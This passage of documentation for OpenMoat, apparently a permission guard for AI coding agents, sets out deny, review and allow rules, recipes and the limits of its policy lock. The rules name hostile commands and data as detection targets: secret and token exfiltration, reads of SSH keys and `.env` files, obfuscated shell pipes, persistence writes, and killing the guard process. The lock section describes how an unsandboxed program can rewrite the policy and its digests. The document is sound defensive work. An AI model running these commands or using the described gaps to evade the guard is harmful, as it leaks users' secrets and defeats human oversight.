| deny | `wsl-crossing` | Windows: work handed to the Windows Subsystem for Linux, whose files and commands no Windows path rule names (ADR-083). Words are read as Win32 reads a path (either slash, any case, trailing dots and spaces, an NTFS stream, `.` and empty parts, with or without `.exe`). `@wsl <launcher>`: a command whose program is `wsl`, `wslg`, `wslconfig` (`wslcon~N`), `bash.exe` in `System32`, `Sysnative`, `SysWOW64` or under `WinSxS`, or a listed Store distribution's launcher (`ubuntu`, `ubuntu2204`, `debian`, `kali`, …); also the program word of each `cmd`, `powershell` or `pwsh` segment after the shell's options (read from tables: PowerShell's values skipped, `cmd`'s `/cwsl` and `//c`; a bare `bash` there too), the program a launching program names (`start`, `Start-Process`, `saps`, `explorer`, `wt`, `runas`, `conhost`, `Invoke-Item`), `./bash.exe` run in a system folder, and a hard link to a launcher (`fsutil hardlink`, `mklink /H`, `New-Item -ItemType HardLink`); `@wsl share`: a word starting with `\\` or `//` with `wsl$` or `wsl.localhost` as a component (`net use Z: \\wsl$\Ubuntu`, `-Path:\\wsl$\x`, the `\\?\UNC\` and `GLOBALROOT` forms, a `file:` URL); reads and writes of those paths (case-insensitive where paths are), and reads of the launchers in `C:/Windows` and `C:/Program Files/WSL`, so a renamed copy is denied too. A runner line that is not simple (PowerShell: any `$` outside single quotes, parenthesis, bracket, brace, `::`, `@`, backquote, call operator, `-join`/`-replace`/`-split`/`-f` operator, `New-Object`, `Add-Type`; `cmd`: `^`, `%`, `!`, a block, `for`, `call`) or built at run time (`^`, `%x%`, `!x!`, joined strings, a `$` or `(` after `&`, `$( … )` in a double-quoted string, `iex`, `gcm`, `icm`, `[scriptblock]`, `-EncodedCommand`, an unknown PowerShell option, any `wt` line, a `>` into a script file, `forfiles` with `/m` or `@path`, a launching program's `$` or `(` program, a `*` or `?` in a program word or a path under `Windows\` or `Program Files\WSL\`), one that names `wsl`, `wslg`, `wslconfig` or `bash` anywhere, and `./bash.exe` in a folder not known are `@opaque-code <runner>`, which `opaque-code` holds for review. A bare `bash` elsewhere (Git Bash's) is not a launcher. `hook_only` (§2) |
| deny | `shell-rc` | writes to `~/.zshrc`, `~/.bashrc`, `~/.profile` and friends, to the login and logout files (`~/.zlogin`, `~/.zlogout`, `~/.bash_login`, `~/.bash_logout`, `~/.login`), the other shells' startup files (fish's `~/.config/fish/config.fish`, `conf.d/` and `functions/`, `~/.cshrc`, `~/.tcshrc`, `~/.kshrc`, `~/.mkshrc`) and the drop-in folders `~/.bashrc.d/` and `~/.zshrc.d/`, and to the files curl and wget read on every run (`~/.curlrc`, `~/_curlrc`, `~/.config/curlrc`, `~/.wgetrc`, `~/.config/wget/`) |
| deny | `cloud-metadata` | network to instance metadata and link-local services (`169.254.*`, `fe80:*`, `fd00:ec2::254`, `100.100.100.200`, `metadata.google.internal`, `metadata.goog`), for shell network and for a host fetch tool alike |
| deny | `token-egress` | a token of a well-known prefixed format sent to a host that is not its service's, allowed hosts included: GitHub (`ghp_`, `gho_`, `ghu_`, `ghs_`, `ghr_`, `github_pat_`; own hosts `github.com`, `githubusercontent.com`, `ghcr.io`), OpenAI and Anthropic (`sk-`, `sk-proj-`, `sk-ant-`, `sk-svcacct-`, `sk-admin-`; `openai.com`, `anthropic.com`), AWS access key ids (`AKIA…`; `amazonaws.com`, `aws.amazon.com`), Slack (`xoxa-`, `xoxb-`, `xoxp-`, `xoxr-`, `xoxs-`; `slack.com`), Google API keys (`AIza…`; `googleapis.com`, `google.com`), npm (`npm_`; `npmjs.org`, `npmjs.com`) and GitLab (`glpat-`; `gitlab.com`), each with its subdomains. Checked in a fetch or network tool's URL, an MCP URL argument, a web search query, and the arguments of a command that connects to a host (the `curl`, `wget`, `nc`, `ssh` family, `git clone/fetch/pull/push/ls-remote`) and of every command piped into one; the destination is every host those arguments name, `--connect-to`/`--resolve` targets and `Host:` headers included, and a destination that cannot be read counts as another host. The atom is `@token-egress <service> <host>`; the token is never in it. Only prefixed formats, the same list audit redaction masks: a commit SHA, a UUID or a base64 blob is never a token. A self-hosted GitLab or GitHub Enterprise server is not the service's host: to send tokens there, narrow the group (`shell: ["@token-egress github *", …]` without that service) |
| deny | `placeholder-egress` | a brokered secret's placeholder sent anywhere but that secret's `host` (§2.1), in the same places as `token-egress`; the atom is `@placeholder-egress <id> <host>` |
| deny | `encoded-egress` | once the session read secret material, a URL a fetch, network or MCP tool opens or names that carries 80 or more characters of base64 or hex (§4.1, ADR-047); the atom is `@encoded-egress <host>` |
| deny | `card-egress` | a payment card number (13 to 19 digits with a card brand's prefix and length, passing the Luhn check, in printed groups or in a card's context: a card field's value, or beside a security code or an expiry; a bare id in a URL is none) sent to a host other than this machine, allowed hosts included, in the same places as `token-egress`; processors' published test numbers are left out (§4.4, ADR-052); the atom is `@pii-egress card <host>` |
| allow | `agent-temp` | reading an agent's own temporary folders, generated from each host spec's `protect.temp_dirs`: Claude Code's (`/tmp/claude-*/`, `/private/tmp/claude-*/`), where it keeps the output of background commands; reads there do not count toward `staging` (ADR-061), so `openmoat policy lint` warns about a read there that is an exclusion or wider than one agent's folder (`/tmp/**`, `/**`); `secrets-paths` still denies a `.env` or key there |
| allow | `project-fs` | read anywhere in `${project}`, including the root itself (a search with no path); write anywhere except `.moat/`, a `.git` at any depth (the root's, a nested repository's, a `gitdir:` file) and the files `runs-later` holds for review (a `.venv`'s `.pth` files, `sitecustomize.py` and `bin/` among them) |
| allow | `dev-shell` | `git status/diff/log/show/branch/add/commit/checkout/switch/fetch/pull/rebase/stash/merge`; `git restore` (each path is an `fs.write`, so `.git`, `.moat` and hook settings need review or are denied; not `.`, `./`, `*`, a `:` pathspec such as `:/`, or `--pathspec-from-file`, which restore the whole tree); the read-only `git ls-files/ls-tree/rev-parse/rev-list/merge-base/cat-file/blame/grep/describe/shortlog/check-ignore`, `git worktree list`, `git reflog` and `git reflog show`, listing tags (`git tag` alone, `-l`/`--list`, `--contains`, `--merged`, `--points-at`, `-n`), `git remote` alone or with `-v`, `git remote get-url`, and reading config (`git config --get/--get-all/--get-regexp/--list/-l`, `git config get/list`) when the read action comes first, after at most one scope option (`--global`, `--show-origin`, …) or `-f <file>`, and `git config <section>.<key>` alone or after one scope option (`git config user.name`, `git config --global user.email`), which prints the value (a value after it, or a subcommand such as `edit`, writes and needs review): git takes options only before the first name, so `git config core.pager '--get…'` is a write and needs review; a config name (`user.name`) is never a host; `ls`, `cat`, `head`, `tail`, `grep`, `rg`, `find`, `pwd`, `echo`, `which`, `printf` (not `printf -v`, which assigns a variable), `command -v`/`-V` and `type` (they print how a name resolves and run nothing), `true`, `jq`; `cd`, `pushd`, `popd`, `mkdir`, `touch`, `cp`, `mv`, `rm` (their path operands are fs actions resolved through `cd` and symlinks, so outside `${project}` they defer, need review or meet a deny); `npm test/run`, `pnpm test/run/build/lint/typecheck/exec`, `yarn test/run/build/lint/exec`, `cargo build/test/check/clippy/fmt/run/doc/bench/nextest/tree/metadata`, `go test/build/vet`, `swift test/build`, `pytest`, `python -m pytest`, `python3 -m pytest`, `python -m venv`, `python3 -m venv` (each directory operand is an `fs.write`), sourcing the project venv's activate script spelled exactly `.venv/bin/activate` or `venv/bin/activate` (`source` or `.`, no arguments; the script is an `fs.read`, so one outside `${project}` defers), `make` with no arguments, `make test/build/check/lint`; other ecosystems' build and test commands, which run the project's own code like `cargo test`: `mvn test/compile/package/verify` (not with a `plugin:goal` such as `exec:exec`), `./gradlew` or `gradle test/build/check`, `dotnet build/test/run` (not with an msbuild `-switch:value` such as `-logger:`, or an `@file`), `bundle exec rspec`, `rspec`, `rake test` (not `-e`/`-p`/`--execute*`, which run Ruby given on the line, or `-g`/`--system`), `php artisan test`, `phpunit`, `cmake -B`/`-S` and `cmake --build` (not `-E`/`-P` or arguments after `--`), `ctest` (not dashboard submission `-D/-M/-T`, scripts `-S` or `--build-and-test`), `terraform fmt/validate` (`plan`, `apply` and `init` defer), `swift run`, `go run` of `.`, a `./` package or `.go` files (not `pkg@version`), a project script `python`/`python3 <file>.py` (also after up to two of `-I`, `-u`, `-B`, `-E`, `-s`, `-S`, `-O`, each a word of its own: `-Ic` runs code) or `node <file>.js/.mjs/.cjs` (the script is an `fs.read`, resolved through symlinks, so one outside `${project}` defers; `python -c` and `node -e` defer), `uv run <command>` (the command is classified on its own; not `--with`), `docker build` (not `--secret`, `--ssh`, `--build-context`, `--network`, `--allow`, `--security-opt`, `--output`/`-o`, `--push`, `--cache-to`, which `docker-secrets` holds for review; `docker compose` defers). `npx <tool>` is not allowed, so it defers: it downloads a tool the project does not have, and the classifier cannot see `node_modules/.bin`. `exec` forms are allowed only because the wrapped program is evaluated on its own. Excluded (they defer, except the `git config` and `git remote` forms, which `git-internals` holds for review): a recursive `rm` (`-r`, `-R`, `-rf`, …) of an operand that may name the project root or reach past it: `.`, `./`, an absolute or `~` path, a `$` variable, any `..`, or an unexpanded `*`, `./*`, `.*` (a recursive removal of a project subdirectory such as `rm -rf build` is allowed; `project-fs` leaves out `.git`, which `git-internals` holds for review), `git merge -s`/`--strategy` (runs a `git-merge-<name>` program), `git checkout .`, `git checkout -- …` and forced checkouts (they discard uncommitted work; the paths `git checkout` restores are `fs.write`s, §3.1), `find -exec/-ok/-delete/-fprint/-fls`, `rg --pre`, `git --upload-pack/--receive-pack`, `go -exec/-toolexec/-vettool`, `cargo --config`, `git grep -O`/`--open-files-in-pager` (runs a pager) and `--textconv`, `git cat-file --textconv/--filters` and `git blame --textconv` (run configured drivers), every other `git tag`, `git remote`, `git config`, `git reflog` and `git worktree` form (they create, delete, change config or contact the remote), `git rebase --exec/-x`, `--interactive/-i`, `--edit-todo`, `--continue`, `--skip` (they run or resume a todo list, which may hold `exec` lines) and `--strategy/-s` (runs a `git-merge-<name>` program), long options by any prefix git accepts, `venv --clear` (empties the directory) and `--upgrade`/`--upgrade-deps` |
| allow | `dev-readonly` | `wc`, `diff`, `tree`; `file`, `stat`, `du` (their operands are `fs.read`s); `fd` (not `-x`/`-X`/`--exec`/`--exec-batch`, which run a program per match); `file` not with `-C` (writes a compiled magic file) or `-f` (reads the names to check from a file); `uname`; `date` alone, with `+FORMAT` and/or `-u` (setting the clock defers); `brew list/ls/info/search/config/--version`; `java -version`/`--version` alone; a version query alone (`--version`, `-V`, `-v` or `version`) of a named toolchain (`git`, `node`, `npm`, `python3`, `cargo`, `rustc`, `go`, `docker`, `uv` and others; a program in the project defers), and a bare `git`; `docker ps/images/logs/version`; `gh pr view/list/diff/checks`, `gh issue view/list`, `gh run list/view`, `gh repo view` (not with `--output`/`-o`); reading `PATH`, `HOME`, `USER`, `SHELL`, `PWD`, `LANG`, `TERM`, `TMPDIR`, `EDITOR` |
| allow | `shell-locals` | `env.set` of a lowercase shell variable (`for f in …`, `n=3`), except the proxy variables (`*_proxy`, `no_proxy`) and npm's `npm_config_*`, which programs read |
| allow | `dev-tools` | `tsc`, `eslint`, `prettier`, `biome`, `vitest`, `jest`, `mocha`, `ruff`, `black`, `mypy`, `golangci-lint`, `gofmt` (`gofmt -w` makes each operand an `fs.write`, and `-cpuprofile FILE` writes `FILE`, so outside the project these defer) |
| allow | `text-tools` | `sed`, `awk`, `sort`, `uniq`, `cut`, `tr`, and a `perl -pi -e` whose program is only substitutions (the `perl @substitute <program>` atom, §3.1); their file operands and the files they write are fs actions, and what the classifier cannot prove read-only (`<program> @<argument>`, §3.1) is excluded, and `opaque-code` holds for review it |
| allow | `registries` | `api.github.com`, `github.com`, npm, crates.io, Go proxy, PyPI (shell clients and `WebFetch` alike) |
| allow | `safe-mcp` | read-only GitHub and filesystem MCP tools |
| review | `git-internals` | writes to a `.git` at any depth (hooks, config, refs, a `gitdir:` file) and `git config`, `git remote`, `git -c` (with a key outside the inert list of §3.1), `git --config-env`, `git --git-dir`, `git --work-tree`, `git --exec-path` in the forms `dev-shell` does not allow, and `git init --template=DIR` with a directory (its hooks are copied into the new repository; an empty `--template=` is not matched): git runs what they name later, outside any sandbox |
| review | `destructive-recoverable` | `git branch -D`, `git branch --delete --force` and their other spellings (`-d -f`, `-df`, `-fd`, `--force --delete`): the commits stay in the reflog for weeks, so this needs review where a force push or `reset --hard` is denied; `dev-shell` excludes these forms of `git branch` |
| review | `provenance-notes` | since 0.16.0: an agent's `git notes` on OpenMoat's provenance notes ref (any argument naming `openmoat`: `--ref openmoat`, `--ref=refs/notes/openmoat`), `git update-ref` of `refs/notes/openmoat`, and `git update-ref --stdin`, whose input names the refs it moves: the notes are a person's record of what agents wrote (ADR-056, [PROVENANCE.md](PROVENANCE.md)); other notes refs and reading history are unchanged, `GIT_NOTES_REF` is denied (`env-poison`) and `git config core.notesRef` needs review (`git-internals`) |
| review | `runs-later` | writes, at any depth, to what CI runs with the repository's secrets once a branch is pushed (`.github/workflows/`, `.gitlab-ci.yml`, `.circleci/`, `azure-pipelines.yml`, `Jenkinsfile`, `.buildkite/`) and to what runs on this machine outside any sandbox (`.husky/`, `.pre-commit-config.yaml`, `lefthook.yml`, `.lefthook.yml`, since 0.17.0 package-manager and build configuration that runs code on the next install, script or build (`.npmrc` `node-options` or `script-shell`, `.yarnrc`, `.yarnrc.yml` `yarnPath`, `.cargo/config.toml` and `.cargo/config` `rustc-wrapper` or `runner`, `bunfig.toml` `preload`, in the project or the home), the editors' project configuration (since 0.17.0 all of it; before, only `.vscode/tasks.json`), whose tasks, launch and run configurations, MCP servers and settings that name a program the editor runs (all of `.vscode/` and the folder, `*.code-workspace`, all of `.idea/` and the folder, and JetBrains' shared `*.run.xml`; ADR-060), and the folders a repository's `core.hooksPath` usually names, `.githooks/`, `.git-hooks/`, `githooks/` and `git-hooks/` (`scripts/git-hooks/` included) with the folders themselves; not every folder named `hooks`, which holds React hooks and docs), including Cline's workspace hooks (`.clinerules/hooks/`, `.cline/hooks/`, every file of which Cline runs on each tool call, and the folders `.clinerules`, `.clinerules/hooks`, `.cline`, `.cline/hooks`; rules files in `.clinerules/` stay ordinary writes), including what an agent host starts in its next session (a project's `.claude/hooks/`, `.mcp.json`, `.cursor/mcp.json` and `.codex/config.toml`, and in the home `~/.claude.json`, `~/.claude/plugins/`, `~/.cursor/mcp.json` and `~/.cursor/cli-config.json`), and OpenClaw's plugin directories (`~/.openclaw/extensions/`, a project's `.openclaw/extensions/`), and GitHub Copilot CLI's repository hook files and MCP servers (`.github/hooks/`, `.github/mcp.json`) and, in the home, `~/.copilot/mcp-config.json`, `~/.copilot/installed-plugins/` and `~/.copilot/agents/`, and pi's extensions, MCP server lists and a project's pi settings (`~/.pi/agent/extensions/`, `~/.pi/agent/mcp.json`, a project's `.pi/extensions/`, `.pi/mcp.json` and `.pi/settings.json`), and Gemini CLI's extensions (`~/.gemini/extensions/`), policy files (`.gemini/policies/` at any depth, `~/.gemini/policies/`: they can allow what OpenMoat leaves to Gemini CLI, and a non-interactive run accepts a project's without a question), custom commands (`.gemini/commands/`, whose shell runs when the person types the command, outside any tool hook) and subagents (`.gemini/agents/`), a repository's GitHub Copilot CLI agents (`.github/agents/`, whose frontmatter may carry hooks), and Claude Code's subagents, skills and slash commands (`.claude/agents/`, `.claude/skills/`, `.claude/commands/`, at any depth, the home's included), and the shared Agent Skills folder `.agents/skills/` (at any depth, the home's included, with the folders `.agents` and `.agents/skills`), which Codex, Cursor, GitHub Copilot CLI, pi, Gemini CLI, OpenCode, goose and Antigravity CLI load into later sessions (one fact, `AGENT_SKILLS` in `crates/openmoat-hosts/src/contract/convention.rs`, named by each of those hosts' specs; before, a clean session wrote it freely), and OpenCode's plugins, custom tools and commands (`plugins/`, `plugin/`, `tools/`, `tool/`, `commands/`, `command/` in `~/.config/opencode` and in a project's `.opencode`, and agents, modes and skills (`agents/`, `agent/`, `modes/`, `mode/`, `skills/`, `skill/`) in both, which set their own prompt, model and permissions or load into every later session, with the folders in `~/.config/opencode` that hold them and its commands and tools; plugins and tools load into OpenCode's process, a project's at start with no prompt, and a command's `` !`…` `` shell runs when the person types it), a project's OpenCode configuration (`opencode.json`, `opencode.jsonc`, `.opencode/opencode.json[c]`, which add plugins, MCP servers and permission rules), the package files OpenCode installs plugin code from (`~/.config/opencode/package.json` and `node_modules/`, a project's `.opencode/package.json`, `~/.cache/opencode/node_modules/`) and `opencode plugin` (a `shell` pattern), which adds a plugin to a project's configuration, and the agents' own commands that save an MCP server, turn a defined one on or start a server's OAuth sign-in (`shell` patterns: `claude mcp add`/`add-json`/`login` and `claude plugin install`, `codex mcp add`/`login`, Cursor's `agent mcp enable`/`login`, `openclaw mcp add`/`set`/`configure`/`login`, `copilot mcp add`/`enable`, `pi mcp add`/`login`, `gemini mcp add`/`enable` and `gemini extensions install`/`link`, `opencode mcp add`/`auth`/`debug`, `hermes mcp` alone and `add`/`install`/`picker`/`configure`/`login`/`reauth`; `mcp list` and `mcp get` stay as they were), and the Continue CLI's `~/.continue/config.yaml`, whose MCP servers it starts, and what every Python start runs, the allowed `pytest` included (a `.pth` file in a `site-packages` or `dist-packages` directory, and `sitecustomize.py` and `usercustomize.py` anywhere: Python imports them from any folder on `sys.path`; a project's `.venv` too, which an install writes, so the OS sandboxes leave them writable), and since 0.17.0 a virtual environment's interpreter and scripts (`.venv/bin/` and `venv/bin/` at any depth, with those folders themselves), which the editor's Python extension and test runners start outside any sandbox, and a dev container's configuration (`.devcontainer/` with the folder itself, `.devcontainer.json`), whose `initializeCommand` the editor runs on this machine, not in the container, when the folder is opened, and Hermes Agent's cron jobs and skills (`~/.hermes/cron/`, `~/.hermes/skills/`), another profile's `config.yaml`, `shell-hooks-allowlist.json`, `.env`, plugins, hooks, skills and cron jobs (`~/.hermes/profiles/*/…`), and a project's `.hermes/plugins/` (loaded with `HERMES_ENABLE_PROJECT_PLUGINS`) with the folders above it (`.hermes`, `.hermes/plugins`), and the folders above a repository's Copilot hooks, its pi files and its OpenCode plugins themselves (`.github/hooks`, `.pi`, `.pi/extensions`, `.opencode`, `.opencode/plugins`, `.opencode/plugin`), whose rename (`mv .pi q`) moves those files with them. OpenClaw's state database (`~/.openclaw/state/`, which holds its exec approvals and the `cron` jobs its Gateway runs; an OpenClaw `cron` add or update is decided as a write of it) is `kernel-self`, so writes to it are denied. `project-fs` and `openmoat allow --dir` leave the project ones out, so the write needs review; reading them stays allowed. Hook only: the OS sandboxes list them as writable, since a deny there would make them unreadable or fail installs that write them (`husky`); the exception is `openmoat run`, which keeps its commands from writing a project's agent configuration, the files each host's spec marks as such (`Protect::runs_later`, ADR-091: every project file above that an agent host loads, Cline's and Gemini CLI's included, but not OpenCode's `.opencode/package.json`, which OpenCode writes itself at start, nor the folders above them, which it keeps from being created, renamed or removed instead), a write the person allowed included: Seatbelt wherever they are, on Linux, within ADR-090's limits, the existing ones and missing folders whose holder exists directly in the project ([SANDBOX.md](SANDBOX.md)). The agents' lines of this rule and of `project-fs` are generated from each host's spec (`crates/openmoat-hosts/tests/protect.rs`) |
| review | `persistence` | writes to `~/Library/LaunchAgents`, `~/.gitconfig`, `~/.config/git`, `~/.config/autostart`, `~/.config/systemd/user`, since 0.17.0 to where every later install fetches packages from (pip's `~/.config/pip/pip.conf`, `~/.pip/pip.conf` and `~/Library/Application Support/pip/pip.conf`, uv's `~/.config/uv/uv.toml`) and to Bun's `~/.bunfig.toml`, and into folders on `PATH` (`~/.local/bin`, `~/bin`, `~/.cargo/bin`, `/usr/local/bin`, `/opt/homebrew/bin`), where a file named after `git`, `ls` or `node` runs in its place later (installers such as `pipx install`, `cargo install`, `brew install` and `npm i -g` are commands, not writes, and keep their verdict; `kernel-self` denies OpenMoat's own names in any `bin`); `crontab`, `at` and `batch` (the job they read is classified too, so a denied command in it stays denied) |
| review | `stops-openmoat` | `pkill` or `killall` with a pattern that could match the process name `openmoat` or `moat`, read as the regular expression it is (`shell/kills.rs`, the atom `@kills <name>`): `pkill -f 'openmoat proxy'`, `killall openmoat`, `pkill -f 'open.*'`, `pkill -f .`, `pkill -x openmoat`, `pkill -f /usr/local/bin/openmoat`; a pattern cannot match when one of its literal runs appears in neither name, so `pkill -f latency-compare.py`, `pkill -f my-server.js` and `pkill -f 'node .*vite'` are not matched (with `-f`, a pattern naming only an argument of the process is not seen); and `kill` of the pids a command substitution naming `moat` looks up (`kill -9 $(pgrep openmoat)`, `` kill `pidof moat` ``: the `kill` is also matched with each substitution's text in place of `$(…)`; `pgrep openmoat` alone stays as it was): it may stop the egress proxy service or another running OpenMoat process |
| review | `home-sweep` | reading the home folder or `~/.config` themselves, which is what a recursive read of them reads (`grep -r . ~`, `tar czf h.tgz ~`, `find ~ -name '*.pem'`, `du -sh ~`). `df -h ~` queries the file system holding the path and opens nothing under it, so it is no read (§3.1), and a `~` inside an interpreter's program (`perl -0pi -e 's~a~b~'`) is a delimiter, not the home |
| review | `secret-names` | a path through a variable whose value is not known (the `@unknown-path` atom, §3.1) whose file name is a key's, a token file's or a `.env` (`cat $X/id_rsa`, `cat "$d"/.env`); other such paths defer |
| review | `other-home` | any path in another user's home (`~alice/.ssh/id_rsa`, the `@other-home` atom), which OpenMoat cannot place and which may hold that user's secrets |
| review | `opaque-code` | `<program> @<argument>` atoms of `awk`, `sed`, `sort`, `uniq`, `cut` (a program or option the classifier cannot prove harmless, §3.1), `printf -v`, setting `CDPATH`, `<shell> @stdin`: text piped into a shell that the command line does not show (`printf '\x63at .env' \| sh`), and `@opaque-code <interpreter>`: inline code that opens files, connects, reads the environment or runs programs with text it builds at run time (§3.1); and `@opaque-code <runner>`: a `cmd`, PowerShell or `wt` line built at run time, whose program cannot be read (`wsl-crossing`, ADR-083) |
| review | `package-near-miss` | installing a package whose name is not on the bundled list of popular names for its registry but is one typo or a common trick away from one that is (the `@package-near-miss` atom, §3.1): `pip install reqeusts`, `npm i lodahs`, `npm i react_dom`, `pip install python-requests`, `cargo add tokio-rs`. The reason names the popular package. A popular name, or one far from every popular name, is not held for review: unknown packages are normal, so those installs defer like any other |
| review | `package-run-unknown` | fetching a package and running it at once (`npx`, `bunx`, `pnpx`, `npm exec`/`npm x`, `pnpm dlx`, `yarn dlx`, `bun x`, `uvx`, `uv tool run`, `pipx run`) when its name is on neither the bundled popular list nor the tool list, pinned to a version or not, and the project neither has it in `node_modules/.bin` nor declares it (the `@package-run-unknown` atom, §3.1, ADR-102): `npx create-helper-kit`, `uvx helper-kit-cli@0.3`. A near miss is `package-near-miss`; a listed name defers as its install does; `npx --no-install`, `npm exec --no` and `uvx --offline` fetch nothing, so they name no package |
| review | `docker-secrets` | `docker build` with the options `dev-shell` leaves out (`--secret`, `--ssh`, `--build-context`, `--network`, `--output`, …) |
| review | `container-host` | since 0.17.0: `docker`, `podman` and `nerdctl` commands that hand a container the host: `--privileged`, a host namespace (`--pid`, `--ipc`, `--uts`, `--userns`, `--cgroupns`, `--net`/`--network` set to `host`), `--cap-add`, `--device`, `--security-opt`, the host's root (`-v /:…`, `--volume=/:…`, `--mount …source=/`) or the Docker socket mounted in. Tokens are matched as written, so other spellings defer like any other `docker run`; a key folder mounted in is decided by its path |
| review | `agent-token` | `claude setup-token`, which signs in and prints a new long-lived Claude Code login token: the person may want one (a CI secret), the agent should not make one unasked |
| defer | `local-net` | network to `localhost`, `127.0.0.1`, `::1`, fetches included: without it the `net` default would deny local services |
| defaults | `default`, `default.net`, `default.fetch`, `default.web.search`, `default.tool.unknown` | everything else defers to the agent's own permission prompt (installs, pushes and publishing included); outbound network to unlisted hosts is denied; a `WebFetch` of an unlisted URL defers (ADR-017), and so does a `curl` or `wget` that sends nothing (§4, ADR-035) and a browser MCP call that only opens a page (§4, ADR-047); a `WebSearch` is allowed and recorded, and needs review once the session read secret material; a tool the adapter cannot classify defers |

MCP calls are judged by name **and** by what their arguments touch: adapters map path-like arguments (`path`, `paths`, `file_path`, `source`, `destination`, …) to `fs.read`/`fs.write` atoms (write for `write_*`, `edit_*`, `move_*`, `delete_*`-shaped tools and for `destination`/`target`) and URL-like arguments (`url`, `uri`, `endpoint`) to `net` atoms, so `mcp__filesystem__read_file {path: ~/.aws/credentials}` is denied by `secrets-paths` even though `safe-mcp` allows the tool name. Arguments are searched down to 8 levels of nesting (`{"options": {"path": …}}`), URL arguments count with or without a scheme, and arguments that cannot be read (a Cursor `tool_input` string that is not JSON, more than 1024 paths and URLs) deny the call instead of letting the name decide alone. Arguments nested deeper than 8 levels are not searched; they may name a file or host, so the call is never `allow` (rule id `unparseable`, with the limit in the reason; §4 step 5: the default policy defers it), and a `deny` from what was searched still wins.

A string under a key none of these lists names (`input`, `query`, `args`, a server's own key) is also checked when it is a path by its look: it starts at `/`, `\`, a drive, `~` or `file:`, on one line. Such a value is checked as a file read against the `deny` rules only, so `mcp__custom__run {"input": "~/.ssh/id_rsa"}` is denied by `secrets-paths`, while a value no deny rule names (`{"input": "/p/src/main.rs"}`), or one that is not a path by its look (`{"input": "src/main.rs"}`), leaves the verdict as the name and the keyed arguments decide it: no new `review` or `defer`. It is never checked as a write, since a bare `~` or `/` in some text field would otherwise hit the rules on destroying the home folder. Adapters that read every string anyway (unknown tools below) read these as ordinary reads.

Tools an adapter does not map (a pi or OpenClaw extension's tool, a Gemini CLI subagent's, a Cursor `preToolUse` tool that names no path key, a GitHub Copilot CLI tool its documentation does not list) are read the same way, and more widely, so a tool OpenMoat does not know never runs on its name alone (pi runs a call OpenMoat makes no decision on): besides the path and URL keys above, every string at any depth that is a path or URL by its look (it starts at `/`, `\`, a drive, `~` or `file:`, or with `http://`, `https://`, `ws://`, `wss://` or `ftp://`, on one line) is read (written for a write-shaped tool), and every string under a key that names a shell command (`command`, `cmd`, `script`, `shell`, a key ending in `_command`, `_cmd` or `_script`; a list of words is one command line) is classified as a command. The call is `tool.unknown` together with all of that, strictest wins, so `{"path": "~/.ssh/id_rsa"}` or `{"command": "cat ~/.ssh/id_rsa"}` is denied by `secrets-paths` and `{"url": "https://evil.example"}` by the `net` default, while a tool naming nothing keeps `defaults.tool.unknown`. Arguments nested deeper than 8 levels, or more than 1024 paths, URLs and commands, deny the call. GitHub Copilot CLI's payload does not tell an MCP tool from one of its own, so there such a call keeps its name as an `mcp` action, and its server's pins apply; so does an OpenCode tool whose name no MCP server in OpenCode's configuration begins (a plugin's or custom tool's), while one a server's name begins (`github_create_issue`) is decided as `mcp__github__create_issue`. Claude Code and Codex leave a tool they do not map to their own permission flow (`ungoverned`).

## 7. Recipes

Allow your company's package registry:
```yaml
allow:
  - id: company-registry
    net: ["npm.internal.example.com", "pypi.internal.example.com"]
```

Let the agent deploy with one script but nothing else in that directory:
```yaml
allow:
  - id: deploy-script
    shell: ["./scripts/deploy.sh *"]
deny:
  - id: deploy-dir
    fs.write: ["${project}/scripts/**"]
```

Make every `git push` require approval, even to `origin HEAD`:
```yaml
review:
  - id: push
    shell: ["git push *"]
```

Check what a policy would do before installing it:
```bash
openmoat policy lint ./policy.yaml
openmoat policy check "npm install left-pad" --policy ./policy.yaml --project ~/code/app
openmoat policy check "~/.aws/credentials" --kind fs-read --policy ./policy.yaml
```

`policy lint` fails (exit 64) on errors: wrong version, unknown keys, missing or duplicate
ids, empty rules, bad globs or shell patterns, `executables` paths that are not absolute
(`/usr/bin/git` or `C:/…`). It prints warnings, and still exits 0, for rules that cannot
decide anything because an earlier list already matches everything they match: a `review`
pattern covered by an `allow` pattern (allow is evaluated first, e.g. allow `cargo *` makes
review `cargo publish*` unreachable), an `allow` pattern covered by a `deny` pattern (a `net`
pattern covers a `fetch` pattern, not the reverse), the old names `ask:` and `ask`
(`review:` and `review` since 0.14.0, §1), and
`defaults` keys that are not a known kind (`netw: deny` is silently ignored otherwise). The
check is conservative: a list with `!` exclusions is never assumed to cover anything, so no
warning does not prove a rule is reachable.

## 8. The policy lock

`openmoat init` records SHA-256 digests of the policy file and of every host hook file it
installed in `~/.moat/policy.lock`. `openmoat guard` recomputes them on every call; if any
pinned file changed or disappeared, every call is denied with rule `kernel-integrity`
until a person re-pins with `openmoat doctor --accept` (refused outside an interactive terminal) or
by re-running `openmoat init` (over an existing lock it refuses when an agent is among its parent
processes, and over drift when it has no terminal; a first install has no lock and is not
checked). Edit the policy, then run `openmoat doctor --accept`. Which hook files are pinned is decided only by `openmoat init`: it keeps the ones already in the lock and adds those installed in the directories it records (its own value of each agent's directory variable, such as `CLAUDE_CONFIG_DIR`, `CODEX_HOME` or `HERMES_HOME`, listed in [INSTALL.md](INSTALL.md#non-default-config-directories), else the recorded or default ones). `openmoat doctor --accept`, `openmoat allow` and `openmoat trust` re-pin exactly the files already in the lock, plus OpenMoat's own state files (`trust.json` once `openmoat trust` writes it), so running them from a shell where those variables differ from the agent's never drops the agent's hook file; `openmoat doctor` and `openmoat status` name a hook file installed under the current environment that the lock does not pin, and a pinned one outside it. A pinned file is identified by its location, so replacing it with a symlink, or re-pointing an existing link, counts as a modification even when the bytes read through it are unchanged. The same holds for a directory on its path: if `~/.claude` is moved and replaced by a link to a copy, `settings.json` resolves somewhere else and is reported as modified.

<a id="what-the-lock-is-not"></a>**What the lock is not.** The lock is a list of
SHA-256 digests in a file, with no key and no signature. It catches a change the agent
makes through its tools, and the agents' OS sandboxes stop the commands inside them
from changing `~/.moat` and the hook files at all (§9, [SANDBOX.md](SANDBOX.md)). It
does not stop a program that runs as the same user outside any sandbox: such a program
can change the policy and write new digests into the lock, and `openmoat guard` then finds
nothing wrong. In hook-only mode (OpenClaw, GitHub Copilot CLI, pi, Gemini CLI, OpenCode,
Hermes Agent, the Cline CLI, goose, the Antigravity CLI, Claude Code and Cursor on native Windows, or a sandbox
that is off) every program an allowed command starts is such a program.
There the OS sandboxes (the agents' own sandboxes in the Standard tier, `openmoat run` and
`openmoat run --isolate`) are the protection; `openmoat status` shows which agents have one. A root user or a replaced `openmoat` binary is out of scope as well
